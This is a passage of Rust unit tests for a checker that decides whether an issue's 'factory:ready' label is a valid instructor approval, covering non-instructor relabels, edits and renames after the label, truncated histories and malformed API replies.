    })
}

fn labeled_by(at: &str, actor: Option<Actor>) -> TimelineNode {
    TimelineNode::LabeledEvent(LabelChange {
        created_at: at.into(),
        actor,
        label: LabelName { name: READY.into() },
    })
}

fn swap_by(at: &str, login: &str) -> [TimelineNode; 2] {
    [unlabeled(at, login), labeled(at, login, "factory:triage")]
}

fn claimed(issue: &ApprovalIssue) -> Approval {
    judge_claimed_approval(issue, READY, &project_identity(None), &names(&["tom"]))
}

#[test]
fn judge_claimed_approval_approves_the_newest_label_in_force() {
    let issue = issue_of(vec![labeled(LABELED, "Tom", READY)], &[], None, None);
    assert_eq!(claimed(&issue), approved(LABELED, "Tom"));
    let again = issue_of(
        vec![
            labeled(BEFORE, "tom", READY),
            unlabeled(LABELED, "tom"),
            labeled(AFTER, "tom", READY),
        ],
        &[],
        None,
        None,
    );
    assert_eq!(claimed(&again), approved(AFTER, "tom"));
}

#[test]
fn judge_claimed_approval_approves_the_label_the_projects_removal_took_off_in_any_case() {
    for login in [PROJECT, "Softfac-Bot", "SOFTFAC-BOT"] {
        let mut events = vec![labeled(LABELED, "tom", READY)];
        events.extend(swap_by(AFTER, login));
        let issue = issue_of(events, &[], None, None);
        assert_eq!(claimed(&issue), approved(LABELED, "tom"), "{login}");
    }
    let mut events = vec![
        labeled(LABELED, "tom", READY),
        labeled(LABELED, "eve", "bug"),
    ];
    events.extend(swap_by(AFTER, PROJECT));
    events.push(labeled(LATER, PROJECT, "factory:building"));
    assert_eq!(
        claimed(&issue_of(events, &[], None, None)),
        approved(LABELED, "tom")
    );
}

#[test]
fn judge_claimed_approval_refuses_the_projects_removal_with_no_label_before_it() {
    let not_found = refused(Refusal::LabelNotFound);
    let alone = issue_of(swap_by(AFTER, PROJECT).into(), &[], None, None);
    assert_eq!(claimed(&alone), not_found);
    let removals = issue_of(
        vec![unlabeled(LABELED, "tom"), unlabeled(AFTER, PROJECT)],
        &[],
        None,
        None,
    );
    assert_eq!(claimed(&removals), not_found);
    let withdrawn = issue_of(
        vec![
            labeled(BEFORE, "tom", READY),
            unlabeled(LABELED, "tom"),
            unlabeled(AFTER, PROJECT),
        ],
        &[],
        None,
        None,
    );
    assert_eq!(claimed(&withdrawn), not_found);
    let mut events = vec![labeled(BEFORE, "tom", READY)];
    events.extend(swap_by(LABELED, PROJECT));
    events.push(labeled(AFTER, "tom", READY));
    events.push(unlabeled(LATER, "tom"));
    assert_eq!(claimed(&issue_of(events, &[], None, None)), not_found);
}

#[test]
fn judge_claimed_approval_refuses_a_removal_by_anyone_else() {
    let not_found = refused(Refusal::LabelNotFound);
    for actor in [Some(user("tom")), Some(user("eve")), None] {
        let issue = issue_of(
            vec![
                labeled(LABELED, "tom", READY),
                unlabeled_by(AFTER, actor.clone()),
            ],
            &[],
            None,
            None,
        );
        assert_eq!(claimed(&issue), not_found, "{actor:?}");
    }
    let issue = issue_of(
        vec![
            labeled(LABELED, "tom", READY),
            unlabeled(AFTER, "softfac-bot-2"),
        ],
        &[],
        None,
        None,
    );
    assert_eq!(claimed(&issue), not_found);
}

#[test]
fn judge_claimed_approval_with_no_label_event_is_refused_as_judge_approval_refuses_it() {
    assert_eq!(
        claimed(&issue_of(vec![], &[], None, None)),
        refused(Refusal::LabelNotFound)
    );
    let page: Vec<TimelineNode> = (0..HISTORY_PAGE).map(|_| renamed(BEFORE, "tom")).collect();
    assert_eq!(
        claimed(&issue_of(page, &[], Some(HISTORY_PAGE as u64 + 1), None)),
        refused(Refusal::LabelHistoryIncomplete)
    );
}

#[test]
fn judge_claimed_approval_refuses_a_label_with_no_actor() {
    let in_force = issue_of(vec![labeled_by(LABELED, None)], &[], None, None);
    assert_eq!(
        claimed(&in_force),
        refused(by_non_instructor(None, LABELED))
    );
    let mut events = vec![labeled_by(LABELED, None)];
    events.extend(swap_by(AFTER, PROJECT));
    assert_eq!(
        claimed(&issue_of(events, &[], None, None)),
        refused(by_non_instructor(None, LABELED))
    );
}

#[test]
fn judge_claimed_approval_refuses_a_label_by_a_non_instructor_or_a_bot() {
    let app = Actor {
        typename: Some("Bot".into()),
        login: "tom".into(),
    };
    for (actor, by) in [(user("eve"), "eve"), (app, "tom")] {
        let in_force = issue_of(
            vec![labeled_by(LABELED, Some(actor.clone()))],
            &[],
            None,
            None,
        );
        assert_eq!(
            claimed(&in_force),
            refused(by_non_instructor(Some(by), LABELED)),
            "{actor:?}"
        );
        let mut events = vec![labeled_by(LABELED, Some(actor.clone()))];
        events.extend(swap_by(AFTER, PROJECT));
        assert_eq!(
            claimed(&issue_of(events, &[], None, None)),
            refused(by_non_instructor(Some(by), LABELED)),
            "{actor:?}"
        );
    }
    let own = issue_of(vec![labeled(LABELED, PROJECT, READY)], &[], None, None);
    assert_eq!(
        claimed(&own),
        refused(by_non_instructor(Some(PROJECT), LABELED))
    );
    let mut events = vec![
        labeled(BEFORE, "tom", READY),
        unlabeled(BEFORE, "tom"),
        labeled(LABELED, "eve", READY),
    ];
    events.extend(swap_by(AFTER, PROJECT));
    assert_eq!(
        claimed(&issue_of(events, &[], None, None)),
        refused(by_non_instructor(Some("eve"), LABELED))
    );
}

#[test]
fn judge_claimed_approval_refuses_a_strangers_edit_or_rename_at_or_after_the_label() {
    let edited = refused(edited_after(LABELED));
    for at in [LABELED, AFTER] {
        let mut events = vec![labeled(LABELED, "tom", READY)];
        events.extend(swap_by(LATER, PROJECT));
        let edit = issue_of(events.clone(), &[(at, "eve")], None, None);
        assert_eq!(claimed(&edit), edited, "edit at {at}");
        let mut renamed_after = events.clone();
        renamed_after.insert(1, renamed(at, "eve"));
        let rename = issue_of(renamed_after, &[], None, None);
        assert_eq!(claimed(&rename), edited, "rename at {at}");
    }
    let mut events = vec![renamed(BEFORE, "eve"), labeled(LABELED, "tom", READY)];
    events.push(renamed(AFTER, "tom"));
    events.extend(swap_by(LATER, PROJECT));
    let issue = issue_of(events, &[(AFTER, "tom"), (BEFORE, "eve")], None, None);
    assert_eq!(claimed(&issue), approved(LABELED, "tom"));
}

#[test]
fn judge_claimed_approval_refuses_an_edit_history_it_cannot_judge() {
    let cut = refused(history_cut(LABELED));
    let edits: Vec<(&str, &str)> = (0..HISTORY_PAGE).map(|_| (AFTER, "tom")).collect();
    let mut events = vec![labeled(LABELED, "tom", READY)];
    events.extend(swap_by(LATER, PROJECT));
    assert_eq!(claimed(&issue_of(events.clone(), &edits, None, None)), cut);
    assert_eq!(
        claimed(&issue_of(
            events.clone(),
            &[(AFTER, "tom")],
            None,
            Some(150)
        )),
        cut
    );
}

#[test]
fn judge_claimed_approval_refuses_a_cut_off_timeline_whose_oldest_event_is_the_label() {
    let mut page = vec![labeled(LABELED, "tom", READY)];
    page.extend((1..HISTORY_PAGE).map(|_| labeled(LATER, "eve", "bug")));
    assert_eq!(
        claimed(&issue_of(
            page.clone(),
            &[],
            Some(HISTORY_PAGE as u64 + 5),
            None
        )),
        refused(timeline_short(LABELED))
    );
    assert_eq!(
        claimed(&issue_of(
            page,
            &[(AFTER, "tom")],
            Some(HISTORY_PAGE as u64 + 5),
            Some(150)
        )),
        refused(history_cut(LABELED))
    );
}

#[test]
fn judge_claimed_approval_agrees_with_judge_approval_on_a_label_in_force() {
    type Shape<'a> = (Vec<TimelineNode>, &'a [(&'a str, &'a str)], Option<u64>);
    let app = Actor {
        typename: Some("Bot".into()),
        login: "tom".into(),
    };
    let actors = [
        Some(user("tom")),
        Some(user("eve")),
        Some(user(PROJECT)),
        Some(app),
        None,
    ];
    let full: Vec<(&str, &str)> = (0..HISTORY_PAGE).map(|_| (AFTER, "tom")).collect();
    let mut cases = Vec::new();
    for actor in &actors {
        let label = || labeled_by(LABELED, actor.clone());
        let shapes: Vec<Shape> = vec![
            (vec![label()], &[], None),
            (
                vec![renamed(BEFORE, "eve"), label()],
                &[(BEFORE, "eve")],
                None,
            ),
            (vec![label()], &[(LABELED, "eve")], None),
            (vec![label()], &[(AFTER, "eve")], None),
            (vec![label()], &[(AFTER, "tom")], None),
            (vec![label(), renamed(AFTER, "eve")], &[], None),
            (vec![label(), renamed(LABELED, "tom")], &[], None),
            (vec![label()], &full, None),
            (vec![label()], &[(AFTER, "tom")], Some(150)),
            (
                vec![
                    labeled(BEFORE, "tom", READY),
                    unlabeled(BEFORE, "tom"),
                    label(),
                ],
                &[],
                None,
            ),
        ];
        for (events, edits, edits_total) in shapes {
            cases.push(issue_of(events, edits, None, edits_total));
        }
    }
    cases.push(issue_of(vec![renamed(AFTER, "tom")], &[], None, None));
    let page: Vec<TimelineNode> = (0..HISTORY_PAGE)
        .map(|_| labeled(LATER, "eve", "bug"))
        .collect();
    cases.push(issue_of(page, &[], Some(HISTORY_PAGE as u64 + 5), None));
    for after in [None, Some(renamed(AFTER, "eve"))] {
        let mut page = vec![
            labeled(BEFORE, "eve", "bug"),
            labeled(LABELED, "tom", READY),
        ];
        page.extend(after);
        page.extend((page.len()..HISTORY_PAGE).map(|_| labeled(LATER, "eve", "bug")));
        cases.push(issue_of(page, &[], Some(HISTORY_PAGE as u64 + 5), None));
    }
    let mut same_second = vec![
        labeled(LABELED, "eve", "bug"),
        labeled(LABELED, "tom", READY),
    ];
    same_second.extend((2..HISTORY_PAGE).map(|_| labeled(LATER, "eve", "bug")));
    let same_second = issue_of(same_second, &[], Some(HISTORY_PAGE as u64 + 5), None);
    assert_eq!(
        judge_approval(&same_second, READY, &names(&["tom"]), &[]),
        refused(timeline_short(LABELED))
    );
    cases.push(same_second);

    let instructors = names(&["tom"]);
    let mut seen = Vec::new();
    for issue in &cases {
        let fresh = judge_approval(issue, READY, &instructors, &[]);
        assert_eq!(
            judge_claimed_approval(issue, READY, &project_identity(None), &instructors),
            fresh,
            "{issue:?}"
        );
        if !seen.contains(&fresh) {
            seen.push(fresh);
        }
    }
    for outcome in [
        approved(LABELED, "tom"),
        refused(by_non_instructor(Some("eve"), LABELED)),
        refused(by_non_instructor(None, LABELED)),
        refused(edited_after(LABELED)),
        refused(history_cut(LABELED)),
        refused(timeline_short(LABELED)),
        Approval::Refused(Refusal::LabelNotFound),
        Approval::Refused(Refusal::LabelHistoryIncomplete),
    ] {
        assert!(seen.contains(&outcome), "{outcome:?} in {seen:?}");
    }

    let mut oldest = vec![labeled(LABELED, "tom", READY)];
    oldest.extend((1..HISTORY_PAGE).map(|_| labeled(LATER, "eve", "bug")));
    let oldest = issue_of(oldest, &[], Some(HISTORY_PAGE as u64 + 5), None);
    assert_eq!(
        judge_approval(&oldest, READY, &instructors, &[]),
        refused(timeline_short(LABELED))
    );
    assert_eq!(
        judge_claimed_approval(&oldest, READY, &project_identity(None), &instructors),
        refused(timeline_short(LABELED))
    );
    cases.push(oldest);
    for issue in &cases {
        let label = issue
            .timeline_items
            .nodes
            .iter()
            .rev()
            .find_map(|node| match node {
                TimelineNode::LabeledEvent(change) if change.label.name == READY => Some(change),
                _ => None,
            });
        assert_eq!(
            judge_approval(issue, READY, &instructors, &[]),
            judge_chosen_label(issue, label, &instructors, &[]),
            "{issue:?}"
        );
        assert_eq!(
            judge_claimed_approval(issue, READY, &project_identity(None), &instructors),
            judge_chosen_label(issue, label, &instructors, &[]),
            "{issue:?}"
        );
    }
}

#[test]
fn claimed_approval_reads_the_history_once_and_judges_it_as_of_the_claim() {
    let answer = events_reply(
        &[
            ready_on(LABELED, "tom"),
            ready_off(AFTER, "Softfac-Bot"),
            label_event("LabeledEvent", AFTER, "Softfac-Bot", "factory:triage"),
        ],
        None,
        &creation_only("eve"),
    );
    let fake = FakeTracker::answering([Answer::ok(answer)]);
    let found = fake
        .claimed_approval(REPO, 6.into(), &project_identity(None), &names(&["tom"]))
        .unwrap();
    assert_eq!(found, approved(LABELED, "tom"));
    assert_eq!(fake.calls(), vec![approval_call()]);
}

#[test]
fn claimed_approval_with_a_malformed_timestamp_is_a_parse_error() {
    for at in ["2026-10-04 10:00:00Z", "", "yesterday"] {
        for answer in [
            events_reply(
                &[ready_on(LABELED, "tom"), ready_off(at, PROJECT)],
                None,
                &creation_only("tom"),
            ),
            events_reply(
                &[ready_on(LABELED, "tom")],
                Some(e(at, "tom")),
                &[e(CREATED, "tom"), e(AFTER, "tom")],
            ),
        ] {
            let fake = FakeTracker::answering([Answer::ok(answer)]);
            let error = fake
                .claimed_approval(REPO, 6.into(), &project_identity(None), &names(&["tom"]))
                .unwrap_err();
            assert!(is_parse_error_of(Some(error), &approval_call()), "{at:?}");
            assert_eq!(fake.calls(), vec![approval_call()]);
        }
    }
}

#[test]
fn approval_reads_the_real_shapes_and_sends_one_call() {
    let real = r#"{"data":{"repository":{"issue":{"timelineItems":{"totalCount":3,"nodes":[{"__typename":"UnlabeledEvent","createdAt":"2026-10-04T11:36:21Z","actor":{"__typename":"User","login":"rawphp"},"label":{"name":"factory:building"}},{"__typename":"LabeledEvent","createdAt":"2026-10-04T11:36:21Z","actor":{"__typename":"User","login":"rawphp"},"label":{"name":"factory:ready"}},{"__typename":"RenamedTitleEvent","createdAt":"2026-10-04T11:48:55Z","actor":{"__typename":"User","login":"rawphp"}}]},"lastEditedAt":null,"editor":null,"userContentEdits":{"totalCount":1,"nodes":[{"editedAt":"2026-10-04T09:50:06Z","editor":{"__typename":"User","login":"outside-user"}}]}}}}}"#;
    assert_eq!(
        approval_of(real, &["rawphp"]),
        approved("2026-10-04T11:36:21Z", "rawphp")
    );
}

#[test]
fn an_outside_authors_unedited_report_labelled_by_an_instructor_is_approved() {
    let answer = events_reply(
        &[ready_on(LABELED, "tom")],
        None,
        &creation_only("outsider"),
    );
    assert_eq!(approval_of(&answer, &["tom"]), approved(LABELED, "tom"));
}

#[test]
fn an_issue_with_no_history_at_all_is_approved_when_an_instructor_labelled_it() {
    let answer = events_reply(&[ready_on(LABELED, "tom")], None, &[]);
    assert_eq!(approval_of(&answer, &["tom"]), approved(LABELED, "tom"));
}

#[test]
fn the_instructor_comparison_ignores_case() {
    let answer = events_reply(
        &[ready_on(LABELED, "TomK")],
        Some(e(AFTER, "TOMK")),
        &[e(CREATED, "outsider"), e(AFTER, "TOMK")],
    );
    assert_eq!(approval_of(&answer, &["tomk"]), approved(LABELED, "TomK"));
}

#[test]
fn other_labels_in_the_events_are_ignored() {
    let answer = events_reply(
        &[
            label_event("LabeledEvent", "2026-10-04T09:00:00Z", "eve", "bug"),
            ready_on(LABELED, "tom"),
            label_event("UnlabeledEvent", AFTER, "eve", "bug"),
            label_event("LabeledEvent", AFTER, "eve", "factory:readyish"),
        ],
        None,
        &creation_only("eve"),
    );
    assert_eq!(approval_of(&answer, &["tom"]), approved(LABELED, "tom"));
}

#[test]
fn a_label_applied_removed_and_applied_again_by_an_instructor_counts_the_later_event() {
    let answer = events_reply(
        &[
            ready_on("2026-10-04T09:00:00Z", "eve"),
            ready_off("2026-10-04T09:30:00Z", "tom"),
            ready_on(LABELED, "tom"),
        ],
        None,
        &creation_only("eve"),
    );
    assert_eq!(approval_of(&answer, &["tom"]), approved(LABELED, "tom"));
}

#[test]
fn a_label_applied_by_an_instructor_then_reapplied_by_a_non_instructor_is_refused() {
    let answer = events_reply(
        &[
            ready_on("2026-10-04T09:00:00Z", "tom"),
            ready_off("2026-10-04T09:30:00Z", "tom"),
            ready_on(LABELED, "eve"),
        ],
        None,
        &creation_only("eve"),
    );
    assert_eq!(
        approval_of(&answer, &["tom"]),
        refused(by_non_instructor(Some("eve"), LABELED))
    );
}

#[test]
fn a_label_applied_by_a_non_instructor_is_refused() {
    let answer = events_reply(&[ready_on(LABELED, "eve")], None, &creation_only("eve"));
    assert_eq!(
        approval_of(&answer, &["tom"]),
        refused(by_non_instructor(Some("eve"), LABELED))
    );
}

#[test]
fn a_label_applied_by_a_deleted_account_is_refused() {
    let answer = events_reply(&[ready_on(LABELED, NOBODY)], None, &creation_only("tom"));
    assert_eq!(
        approval_of(&answer, &["tom"]),
        refused(by_non_instructor(None, LABELED))
    );
}

#[test]
fn a_label_that_was_removed_and_not_applied_again_is_not_found() {
    let answer = events_reply(
        &[
            ready_on("2026-10-04T09:00:00Z", "tom"),
            ready_off(LABELED, "tom"),
        ],
        None,
        &creation_only("tom"),
    );
    assert_eq!(
        approval_of(&answer, &["tom"]),
        refused(Refusal::LabelNotFound)
    );
}

#[test]
fn no_label_events_at_all_is_not_found() {
    let answer = events_reply(&[], None, &creation_only("tom"));
    assert_eq!(
        approval_of(&answer, &["tom"]),
        refused(Refusal::LabelNotFound)
    );
}

fn noise(n: usize) -> Vec<Value> {
    (0..n)
        .map(|i| {
            label_event(
                if i % 2 == 0 {
                    "LabeledEvent"
                } else {
                    "UnlabeledEvent"
                },
                "2026-10-04T09:00:00Z",
                "tom",
                "bug",
            )
        })
        .collect()
}

#[test]
fn a_hundred_events_of_a_longer_history_without_the_label_is_incomplete() {
    let answer = approval_reply(&noise(100), 150, None, &creation_only("tom"));
    assert_eq!(
        approval_of(&answer, &["tom"]),
        refused(Refusal::LabelHistoryIncomplete)
    );
}

#[test]
fn a_label_found_among_the_newest_hundred_is_enough_whatever_the_total() {
    let mut events = noise(99);
    events.push(ready_on(LABELED, "tom"));
    let answer = approval_reply(&events, 400, None, &creation_only("tom"));
    assert_eq!(approval_of(&answer, &["tom"]), approved(LABELED, "tom"));
}

#[test]
fn a_removal_among_the_newest_hundred_is_not_a_missing_history() {
    let mut events = vec![ready_on("2026-10-04T08:30:00Z", "tom")];
    events.extend(noise(98));
    events.push(ready_off(LABELED, "tom"));
    let answer = approval_reply(&events, 100, None, &creation_only("tom"));
    assert_eq!(
        approval_of(&answer, &["tom"]),
        refused(Refusal::LabelNotFound)
    );
}

#[test]
fn a_complete_hundred_or_a_short_page_without_the_label_is_only_not_found() {
    let whole = approval_reply(&noise(100), 100, None, &creation_only("tom"));
    assert_eq!(
        approval_of(&whole, &["tom"]),
        refused(Refusal::LabelNotFound)
    );
    let short = approval_reply(&noise(99), 120, None, &creation_only("tom"));
    assert_eq!(
        approval_of(&short, &["tom"]),
        refused(Refusal::LabelNotFound)
    );
}

#[test]
fn an_instructor_edit_after_the_label_is_approved() {
    let answer = events_reply(
        &[ready_on(LABELED, "tom")],
        Some(e(AFTER, "amy")),
        &[e(CREATED, "eve"), e(AFTER, "amy")],
    );
    assert_eq!(
        approval_of(&answer, &["tom", "amy"]),
        approved(LABELED, "tom")
    );
}

#[test]
fn a_non_instructor_edit_after_the_label_is_refused() {
    let answer = events_reply(
        &[ready_on(LABELED, "tom")],
        Some(e(AFTER, "eve")),
        &[e(CREATED, "eve"), e(AFTER, "eve")],
    );
    assert_eq!(
        approval_of(&answer, &["tom"]),
        refused(edited_after(LABELED))
    );
}

#[test]
fn a_non_instructor_edit_followed_by_an_instructor_edit_is_refused() {
    let answer = events_reply(
        &[ready_on(LABELED, "tom")],
        Some(e(LATER, "tom")),
        &[e(CREATED, "eve"), e(AFTER, "eve"), e(LATER, "tom")],
    );
    assert_eq!(
        approval_of(&answer, &["tom"]),
        refused(edited_after(LABELED))
    );
}

#[test]
fn an_edit_by_a_deleted_account_after_the_label_is_refused() {
    let answer = events_reply(
        &[ready_on(LABELED, "tom")],
        Some(e(AFTER, NOBODY)),
        &[e(CREATED, "eve"), e(AFTER, NOBODY)],
    );
    assert_eq!(
        approval_of(&answer, &["tom"]),
        refused(edited_after(LABELED))
    );
}

#[test]
fn edits_before_the_label_are_ignored_whoever_made_them() {
    let answer = events_reply(
        &[ready_on(LABELED, "tom")],
        Some(e("2026-10-04T09:30:00Z", "eve")),
        &[
            e(CREATED, "eve"),
            e("2026-10-04T09:00:00Z", NOBODY),
            e("2026-10-04T09:30:00Z", "eve"),
        ],
    );
    assert_eq!(approval_of(&answer, &["tom"]), approved(LABELED, "tom"));
}

#[test]
fn an_edit_in_the_same_second_as_the_label_counts_as_after_it() {
    let stranger = events_reply(
        &[ready_on(LABELED, "tom")],
        Some(e(LABELED, "eve")),
        &[e(CREATED, "eve"), e(LABELED, "eve")],
    );
    assert_eq!(
        approval_of(&stranger, &["tom"]),
        refused(edited_after(LABELED))
    );
    let instructor = events_reply(
        &[ready_on(LABELED, "tom")],
        Some(e(LABELED, "tom")),
        &[e(CREATED, "eve"), e(LABELED, "tom")],
    );
    assert_eq!(approval_of(&instructor, &["tom"]), approved(LABELED, "tom"));
    let before = events_reply(
        &[ready_on(LABELED, "tom")],
        Some(e("2026-10-04T09:59:59Z", "eve")),
        &[e(CREATED, "eve"), e("2026-10-04T09:59:59Z", "eve")],
    );
    assert_eq!(approval_of(&before, &["tom"]), approved(LABELED, "tom"));
}

#[test]
fn only_the_label_that_is_in_force_sets_the_cut_off_for_edits() {
    let answer = events_reply(
        &[
            ready_on("2026-10-04T09:00:00Z", "tom"),
            ready_off("2026-10-04T09:10:00Z", "tom"),
            ready_on(LABELED, "tom"),
        ],
        Some(e("2026-10-04T09:30:00Z", "eve")),
        &[e(CREATED, "eve"), e("2026-10-04T09:30:00Z", "eve")],
    );
    assert_eq!(approval_of(&answer, &["tom"]), approved(LABELED, "tom"));
}

fn seconds_after_label(n: usize) -> Vec<String> {
    (0..n)
        .map(|i| format!("2026-10-04T10:{}:{}Z", pad(1 + i / 60), pad(i % 60)))
        .collect()
}

#[test]
fn a_full_page_of_edits_is_an_incomplete_history() {
    let times = seconds_after_label(100);
    let history = |n: usize| -> Vec<Edit> { times[..n].iter().map(|t| e(t, "tom")).collect() };
    let last = |n: usize| -> Option<Edit> { Some(e(&times[n - 1], "tom")) };
    let events = || vec![ready_on(LABELED, "tom")];
    assert_eq!(
        approval_of(&events_reply(&events(), last(99), &history(99)), &["tom"]),
        approved(LABELED, "tom")
    );
    assert_eq!(
        approval_of(&events_reply(&events(), last(100), &history(100)), &["tom"]),
        refused(history_cut(LABELED))
    );
}

#[test]
fn an_edit_total_above_the_page_is_an_incomplete_history_when_the_label_may_be_hidden() {
    let nodes = [e(LATER, "tom"), e(AFTER, "tom")];
    let last = Some(e(LATER, "tom"));
    let run = |total: usize| {
        approval_of(
            &approval_reply_raw(&[ready_on(LABELED, "tom")], 1, last, &nodes, total),
            &["tom"],
        )
    };
    assert_eq!(run(2), approved(LABELED, "tom"));
    assert_eq!(run(5), refused(history_cut(LABELED)));
}

#[test]
fn the_newest_edit_entry_must_be_the_last_edit() {
    let create = e(CREATED, "tom");
    let last = Some(e(AFTER, "tom"));
    let run = |nodes: &[Edit]| {
        approval_of(
            &approval_reply_raw(&[ready_on(LABELED, "tom")], 1, last, nodes, nodes.len()),
            &["tom", "amy"],
        )
    };
    assert_eq!(run(&[e(AFTER, "tom"), create]), approved(LABELED, "tom"));
    let wrong: [&[Edit]; 4] = [
        &[e("2026-10-04T10:20:00Z", "tom"), create],
        &[e(AFTER, "amy"), create],
        &[create],
        &[],
    ];
    for nodes in wrong {
        assert_eq!(run(nodes), refused(history_cut(LABELED)));
    }
}

#[test]
fn a_visible_stranger_edit_is_named_even_when_the_history_is_also_cut_off() {
    let nodes = [e(AFTER, "eve"), e(CREATED, "tom")];
    let answer = approval_reply_raw(
        &[ready_on(LABELED, "tom")],
        1,
        Some(e(AFTER, "eve")),
        &nodes,
        9,
    );
    assert_eq!(
        approval_of(&answer, &["tom"]),
        refused(edited_after(LABELED))
    );
}

#[test]
fn the_label_is_judged_before_the_edits() {
    let answer = events_reply(
        &[ready_on(LABELED, "eve")],
        Some(e(AFTER, "eve")),
        &[e(CREATED, "eve"), e(AFTER, "eve")],
    );
    assert_eq!(
        approval_of(&answer, &["tom"]),
        refused(by_non_instructor(Some("eve"), LABELED))
    );
}

#[test]
fn approval_with_no_instructors_approves_nothing() {
    let answer = events_reply(&[ready_on(LABELED, "tom")], None, &creation_only("tom"));
    assert_eq!(
        approval_of(&answer, &[]),
        refused(by_non_instructor(Some("tom"), LABELED))
    );
}

fn approval_error(answer: &str) -> Option<TrackerError> {
    let fake = FakeTracker::answering([Answer::ok(answer)]);
    fake.approval(REPO, 6.into(), &names(&["tom"]), &[]).err()
}

fn is_parse_error_of(error: Option<TrackerError>, call: &[String]) -> bool {
    match error {
        Some(TrackerError::Other {
            kind: OtherKind::Parse,
            message,
        }) => message.starts_with(&format!(
            "`{}` returned unexpected output",
            command_text(call)
        )),
        _ => false,
    }
}

fn is_approval_parse_error(answer: &str) -> bool {
    is_parse_error_of(approval_error(answer), &approval_call())
}

#[test]
fn approval_answers_that_cannot_be_read_are_parse_errors() {
    let good = |events: Value, edits: Value| {
        json!({"data": {"repository": {"issue": {
            "timelineItems": {"totalCount": 1, "nodes": events},
            "lastEditedAt": null,
            "editor": null,
            "userContentEdits": edits,
        }}}})
        .to_string()
    };
    let edits = edits_json(&[e(CREATED, "tom")], 1);
    assert!(!is_approval_parse_error(&good(
        json!([ready_on(LABELED, "tom")]),
        edits.clone()
    )));

    for bad in [
        "not json",
        "",
        "{}",
        r#"{"data":{"repository":null}}"#,
        r#"{"errors":[{"message":"x"}]}"#,
        r#"{"data":{"repository":{"issue":{"lastEditedAt":null,"editor":null,"userContentEdits":{"totalCount":0,"nodes":[]}}}}}"#,
        r#"{"data":{"repository":{"issue":{"timelineItems":{"totalCount":0,"nodes":[]},"lastEditedAt":null,"editor":null}}}}"#,
        r#"{"data":{"repository":{"issue":{"timelineItems":{"nodes":[]},"lastEditedAt":null,"editor":null,"userContentEdits":{"totalCount":0,"nodes":[]}}}}}"#,
    ] {
        assert!(is_approval_parse_error(bad), "{bad}");
    }
    for broken in [
        json!({"__typename": "LabeledEvent", "actor": {"login": "tom"}, "label": {"name": "factory:ready"}}),
        json!({"__typename": "LabeledEvent", "createdAt": LABELED, "actor": {"login": "tom"}}),
        json!({"createdAt": LABELED, "actor": {"login": "tom"}, "label": {"name": "factory:ready"}}),
        json!({"__typename": "ClosedEvent", "createdAt": LABELED}),
    ] {
        assert!(
            is_approval_parse_error(&good(json!([broken.clone()]), edits.clone())),
            "{broken}"
        );
    }
}

#[test]
fn a_malformed_timestamp_is_a_parse_error() {
    for at in [
        "2026-10-04 10:00:00Z",
        "2026-10-04T10:00:00",
        "",
        "yesterday",
    ] {
        let in_label = events_reply(&[ready_on(at, "tom")], None, &creation_only("tom"));
        assert!(is_approval_parse_error(&in_label), "label at {at}");
        let in_edit = events_reply(
            &[ready_on(LABELED, "tom")],
            Some(e(AFTER, "tom")),
            &[e(CREATED, "tom"), e(at, "tom")],
        );
        assert!(is_approval_parse_error(&in_edit), "edit at {at}");
        let in_last = events_reply(
            &[ready_on(LABELED, "tom")],
            Some(e(at, "tom")),
            &[e(CREATED, "tom"), e(at, "tom")],
        );
        assert!(is_approval_parse_error(&in_last), "last edit at {at}");
        let in_rename = events_reply(
            &[ready_on(LABELED, "tom"), rename_event(at, "tom")],
            None,
            &creation_only("tom"),
        );
        assert!(is_approval_parse_error(&in_rename), "rename at {at}");
    }
}

#[test]
fn a_malformed_last_edited_at_alone_is_a_parse_error() {
    for at in ["2026-10-04 10:00:00Z", "", "yesterday"] {
        let answer = events_reply(
            &[ready_on(LABELED, "tom")],
            Some(e(at, "tom")),
            &[e(CREATED, "tom"), e(AFTER, "tom")],
        );
        assert!(
            is_approval_parse_error(&answer),
            "approval, last edit at {at:?}"
        );

        let fake = FakeTracker::answering([Answer::ok(answer)]);
        let error = fake.text_edited_since(REPO, 6.into(), BEFORE).unwrap_err();
        assert!(
            is_parse_error_of(Some(error), &approval_call()),
            "text_edited_since, last edit at {at:?}"
        );
    }
}

#[test]
fn approval_failures_from_gh_are_errors_with_the_call() {
    let failed = FakeTracker::answering([Answer::fail(1, "HTTP 502")]);
    let error = failed
        .approval(REPO, 6.into(), &names(&["tom"]), &[])
        .unwrap_err();
    assert_eq!(
        error,
        TrackerError::Other {
            kind: OtherKind::NoAnswer,
            message: format!(
                "`{}` exited with status 1: HTTP 502",
                command_text(&approval_call())
            )
        }
    );

    let spawn = FakeTracker::answering([Answer::NotStarted("no such file".into())]);
    let error = spawn
        .approval(REPO, 6.into(), &names(&["tom"]), &[])
        .unwrap_err();
    assert_eq!(
        error,
        TrackerError::Other {
            kind: OtherKind::NotStarted,
            message: format!(
                "cannot start `{}`: no such file",
                command_text(&approval_call())
            )
        }
    );
}

fn renames_after_label(n: usize) -> Vec<Value> {
    seconds_after_label(n)
        .iter()
        .map(|at| rename_event(at, "tom"))
        .collect()
}

#[test]
fn a_title_renamed_by_a_non_instructor_after_the_label_is_refused() {
    let answer = events_reply(
        &[ready_on(LABELED, "tom"), rename_event(AFTER, "eve")],
        None,
        &creation_only("eve"),
    );
    assert_eq!(
        approval_of(&answer, &["tom"]),
        refused(edited_after(LABELED))
    );
}

#[test]
fn a_title_renamed_by_an_instructor_after_the_label_is_approved() {
    let answer = events_reply(
        &[ready_on(LABELED, "tom"), rename_event(AFTER, "AMY")],
        None,
        &creation_only("eve"),
    );
    assert_eq!(
        approval_of(&answer, &["tom", "amy"]),
        approved(LABELED, "tom")
    );
}

#[test]
fn a_rename_by_a_deleted_account_after_the_label_is_refused() {
    let answer = events_reply(
        &[ready_on(LABELED, "tom"), rename_event(AFTER, NOBODY)],
        None,
        &creation_only("eve"),
    );
    assert_eq!(
        approval_of(&answer, &["tom"]),
        refused(edited_after(LABELED))
    );
}

#[test]
fn a_stranger_rename_followed_by_an_instructor_rename_is_refused() {
    let answer = events_reply(
        &[
            ready_on(LABELED, "tom"),
            rename_event(AFTER, "eve"),
            rename_event(LATER, "tom"),
        ],
        None,
        &creation_only("eve"),
    );
    assert_eq!(
        approval_of(&answer, &["tom"]),
        refused(edited_after(LABELED))
    );
}

#[test]
fn a_stranger_rename_is_refused_even_when_every_body_edit_is_an_instructors() {
    let answer = events_reply(
        &[ready_on(LABELED, "tom"), rename_event(LATER, "eve")],
        Some(e(AFTER, "tom")),
        &[e(CREATED, "eve"), e(AFTER, "tom")],
    );
    assert_eq!(
        approval_of(&answer, &["tom"]),
